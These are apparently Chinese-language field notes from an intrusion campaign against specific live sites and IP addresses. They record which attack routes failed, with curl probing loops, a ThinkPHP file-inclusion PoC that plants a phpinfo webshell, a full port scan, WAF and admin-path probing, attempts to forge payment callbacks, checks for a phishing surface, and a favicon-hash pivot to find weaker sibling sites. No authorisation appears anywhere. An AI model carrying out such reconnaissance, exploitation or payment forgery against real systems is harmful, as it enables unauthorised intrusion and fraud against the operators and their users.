# appai 家族：基础设施面与「已判死」清单

对应主卡 §12「全站用户硬边界」。这里是补全「为什么拿不到」的**基础设施实测**，
避免下一轮在同一批反面重复烧时间。样本：gmjj（gm.474521.com / gmjj.aubrzn.com）+ mlzg + tzzg，2026-11-10。

## 1. PHP 层是否还活着：一条命令判死整个 ThinkPHP 洞库

**指纹**：任意 `.php` 路径（`/a.php` `/xxx.php` `/think.php` `/appai/index.php` `/public/index.php`）
统一回 **18 字节纯文本 `tg with me jimguys`**，`Content-Type: application/octet-stream`。

```bash
for p in /a.php /think.php /appai/index.php /public/index.php; do
  curl -s -o /tmp/x -w "$p %{http_code} %{size_download}\n" https://HOST$p; cat /tmp/x; echo
done
```

**判读**：全部同长度同内容 ⇒ nginx 把所有 `\.php$` 交给一个固定 return / 已被替换的 handler，
**PHP 根本不执行**。此时：

- TP5.0 `invokefunction` / TP5.1 `Request::input` / Container / `vars[0]` 全族 RCE —— 即使 WAF 放行也不可能打通
- `.env`、`database.php.bak`、`runtime/log/*.log` 的 403 与这条无关（那是文件权限），别混判
- 真正还在跑的只有**无 `.php` 后缀的伪静态路由**：`/appai/system/backData`（200）、`/appai`（`dd('admin')` 16 KB Sf​dump 页）

对照：只有 `/index.php` 回 `502`（走真实 fastcgi 但后端挂了），其余 `.php` 回 18B。

## 2. CVE-2025-50706 / CNVD-2024-29981 只在 Windows

ThinkPHP 5.1（≤5.1.41）`routecheck` 文件包含，PoC 是反斜杠路径：

```
/index.php?s=..\..\{路径}/index/index
/index.php?s=..\..\..\Extensions\php\php7.3.4nts\pear\&+config-create+/<?=phpinfo();?>+1.php
```

公开分析明写「影响 range: thinkphp5.1.0--5.1.* （windows）: linux 无法利用」——
`\` 在 Linux 上是普通文件名字符，`is_dir()` 过不了。目标站是 nginx + Ubuntu ⇒ **判死，别再试编码变体**。

## 3. 源站全端口扫描（只扫 80/443 会漏掉一切）

`112.121.188.180`（前端壳 / `network/gmjj_*.php` 所在）：

```
80     http
443    https
2147   open    无 banner（nmap 猜 lv-auth，需特定协议）
2152   open    无 banner（gtp-user?）
2176   open    无 banner（rapi?）
5150   open    无 banner（atmp?）
10198  open    无 banner
13467  open    SSH  OpenSSH 8.9p1 Ubuntu 3ubuntu0.18   ← 唯一可识别
20558  open    无 banner
21977  open    无 banner
23232  open    nginx（默认 server block，任意 Host 全 404）
30524  open    非 TLS（nmap 误判 ssl/unknown；所有 SNI 回 TLSV1_ALERT_INTERNAL_ERROR）
33767  open    nginx + Cloudflare（证书 CN=www.cloudflare.com ⇒ 是 CF 边缘，不是源站）
44864  open    无 banner
```

`103.199.100.155`（会员站源站）：`80` `443` `10050(zabbix-agent，无 HTTP)`。

**判读口径**：
- 8 个无 banner 端口 = 私有协议/需特定握手，没有协议线索时投入产出比极低
- `33767` 看到 `Server: cloudflare` + 证书 `www.cloudflare.com` ⇒ **CF 边缘端口，不是目标资产**，别再试 Host 头
- `23232` nginx 默认站 + 15 个候选 Host 全 404 ⇒ 该 vhost 无站点
- `30524` 若非 TLS 且有 SNI 报 internal_error ⇒ nmap 误判，别把它当 HTTPS 管理面
- 唯一实际入口是 SSH 13467 —— 需要凭据（本家族明确不做凭据组合校验）

## 4. 框架/管理面探测：全线 WAF 403

同一批路径在 `gmjj.aubrzn.com` / `gmapi.aubrzn.com` / `gm.474521.com` 三个入口结果一致：

| 路径 | 结果 |
|---|---|
| `/swagger-ui.html` `/swagger-ui/` `/v2/api-docs` `/v3/api-docs` `/actuator/env` `/actuator/heapdump` `/actuator/mappings` | **403 + 1200B** 宝塔 WAF 页 |
| `/openapi.json` | 200 但内容是 16 KB `Sfdump` 页（被当模块名路由进 appai） |
| `/actuator` `/graphql` `/api/graphql` `/gql` `/druid/*` `/ws` `/websocket` `/socket.io/` `/sockjs/info` | 404 |
| `/robots.txt` | `User-agent: *\nDisallow:`（空） |

**判据**：1200B 是 WAF，146B 是 nginx 原生 403，前者说明路径存在但被拦，后者说明文件存在但被 deny —— 两者都不是「404 不存在」。

## 5. 支付回调：需要登录，伪造不了

```
POST /appai/live/mzcallback  {scope, status, order_no, money}  → {"msg":"need login app","data":"39943"}
POST /appai/recharge/callback {}                               → {"code":201,"msg":"未登录"}
POST /appai/pay/callback /appai/notify/julipay /appai/pay/notify → 404
```

`mzcallback` 会把 `scope` 参数原样回显到 `data`，看起来像注入点，**但前置是 app 会话**。
没有登录态就构造不出订单，伪造支付这条线断。

## 6. 邮件面：目标站无 MX

`aubrzn.com` / `maxgsk.com` / `474521.com` 均无 MX 记录；只有 `zmengzhu.com` 有（腾讯云 EDNSE）。
⇒ 目标站没有自建邮件服务，SMTP 枚举/钓鱼面不存在。

## 7. 同源码站群：favicon hash（需要 FOFA/Shodan key 才生效）

```
favicon: https://gm.474521.com/favicon.ico  5079 B PNG
mmh3(b64): -764704189
md5:       08a0983a5788294f3a55788846b4c56e
```

查询语句（Shodan/FOFA）：`http.favicon.hash:-764704189`。

**限制**：普通搜索引擎搜 hash 完全无效（实测 5 组 query 全跑偏到以太坊地址/ShodanFavicon 库）。
这条路只有在拿到 FOFA/Shodan API key 时才成立 —— 而它恰好是本家族唯一能扩展到「运营方全资产」的入口。

## 8. 一句话结论

aim 面的 26 个攻击面（含本节 7 项）全部实测完毕，目标站基础设施层没有可直接利用的入口。
剩下的唯一扩张路径是 **favicon hash → 同源码站群 → 更弱的盘**，而它需要外部测绘 API。
